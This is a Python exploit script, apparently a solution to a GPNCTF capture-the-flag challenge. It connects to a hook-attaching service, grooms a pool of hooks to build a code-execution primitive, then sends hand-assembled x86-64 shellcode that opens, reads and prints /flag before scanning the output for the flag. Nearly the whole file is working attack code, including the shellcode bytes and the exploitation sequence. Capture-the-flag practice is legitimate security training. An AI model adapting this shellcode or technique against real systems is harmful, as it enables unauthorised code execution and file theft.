#!/usr/bin/env python3
import base64, socket, ssl, sys, time, re

HOST = sys.argv[1] if len(sys.argv)>1 else '127.0.0.1'
PORT = int(sys.argv[2]) if len(sys.argv)>2 else 1337
USE_SSL = (len(sys.argv)>3 and sys.argv[3].lower() in ('ssl','--ssl','1','true')) or PORT==443

NPOOL=410
POOLBASE=0x1300
record=[(4401,81,3,4401),(4402,94,16,4402),(4403,255,161,4403),(4404,207,113,4404),(4405,87,9,4405),(4406,90,12,4406),(4407,178,100,4407),(4408,128,50,4408),(4409,87,233,4409),(4410,88,10,4410),(4411,15,177,4411),(4412,5,167,4412),(4413,255,385,4413),(4414,230,136,4414)]
# stage: open('/flag'), read, write(1), exit. Starts with endbr64 for IBT indirect jump.
STAGE=bytes.fromhex(
    'f30f1efa'                  # endbr64
    '48b82f666c6167000000'      # mov rax, "/flag\\0\\0\\0"
    '50'                        # push rax
    '4889e7'                    # mov rdi,rsp
    '31f6'                      # xor esi,esi
    'b802000000'                # mov eax,2
    '0f05'                      # syscall
    '89c7'                      # mov edi,eax
    '4889e6'                    # mov rsi,rsp
    '31d2'                      # xor edx,edx
    'b280'                      # mov dl,0x80
    '31c0'                      # xor eax,eax
    '0f05'                      # syscall
    '89c2'                      # mov edx,eax
    'bf01000000'                # mov edi,1
    '4889e6'                    # mov rsi,rsp
    'b801000000'                # mov eax,1
    '0f05'                      # syscall
    '31ff'                      # xor edi,edi
    'b83c000000'                # mov eax,60
    '0f05'                      # syscall
)

class CLI:
    def __init__(self, host, port, ssl_on=False):
        raw=socket.create_connection((host,port),timeout=60)
        if ssl_on:
            ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            self.s=ctx.wrap_socket(raw, server_hostname=host)
        else: self.s=raw
        self.buf=b''; self.order=[]; self.lbl=0
    def recvu(self, marker=b'> ', timeout=60):
        end=time.time()+timeout
        while time.time()<end:
            if marker in self.buf:
                idx=self.buf.index(marker)+len(marker); out=self.buf[:idx]; self.buf=self.buf[idx:]; return out
            self.s.settimeout(max(0.1,min(1,end-time.time())))
            try:
                c=self.s.recv(65536)
                if not c: break
                self.buf+=c
            except socket.timeout: pass
        out=self.buf; self.buf=b''; return out
    def cmd(self,line):
        self.s.sendall(line.encode()+b'\n')
    def add(self, off):
        self.cmd('add '+hex(off)); out=self.recvu(timeout=45)
        if b'Attached hook' not in out:
            raise RuntimeError(f'add {hex(off)} failed tail={out[-300:]!r}')
        self.lbl+=1; self.order.append(self.lbl); return self.lbl
    def delete_label(self,lbl):
        idx=self.order.index(lbl)+1
        self.cmd('del'); out=self.recvu(b'Delete hook:',timeout=20)
        self.cmd(str(idx)); out2=self.recvu(timeout=30)
        self.order.remove(lbl)
    def sendb64(self,data):
        self.cmd('sendb64 '+base64.b64encode(data).decode()); time.sleep(.1)
    def resume(self):
        self.cmd('resume')
    def drain(self, timeout=10):
        end=time.time()+timeout; out=b''
        while time.time()<end:
            self.s.settimeout(max(0.1,min(1,end-time.time())))
            try:
                c=self.s.recv(65536)
                if not c: break
                out+=c
            except socket.timeout: pass
        return out

def main():
    cli=CLI(HOST,PORT,USE_SSL)
    banner=cli.recvu(timeout=60)
    print('[*] banner',len(banner), banner[-80:])
    pool=[]
    t=time.time()
    print('[*] building pool')
    for i in range(NPOOL):
        pool.append(cli.add(POOLBASE+i*8))
        if (i+1)%50==0: print(' ',i+1,'/',NPOOL,'%.1fs'%(time.time()-t),flush=True)
    print('[*] baking stage0')
    for n,(X,b,slot,Sv) in enumerate(record,1):
        cli.delete_label(pool[slot])
        gen=cli.add(X-2)
        saver=cli.add(Sv)
        cli.delete_label(gen)
        pool[slot]=cli.add(POOLBASE+slot*8)
        cli.delete_label(saver)
        print(' ',n,'/',len(record),hex(X),hex(b),flush=True)
    print('[*] protect data pages')
    cli.add(0x3df8)
    cli.add(0x4018)
    print('[*] sending stage',len(STAGE))
    cli.sendb64(STAGE)
    print('[*] resuming')
    cli.resume()
    out=cli.drain(15)
    sys.stdout.buffer.write(b'\n=== RAW ===\n'+out+b'\n=== END ===\n')
    m=re.search(rb'GPNCTF\{[^}\n]+\}|flag\{[^}\n]+\}',out)
    if m: print('[+] FLAG',m.group(0).decode())
    else: print('[-] no flag')
if __name__=='__main__': main()
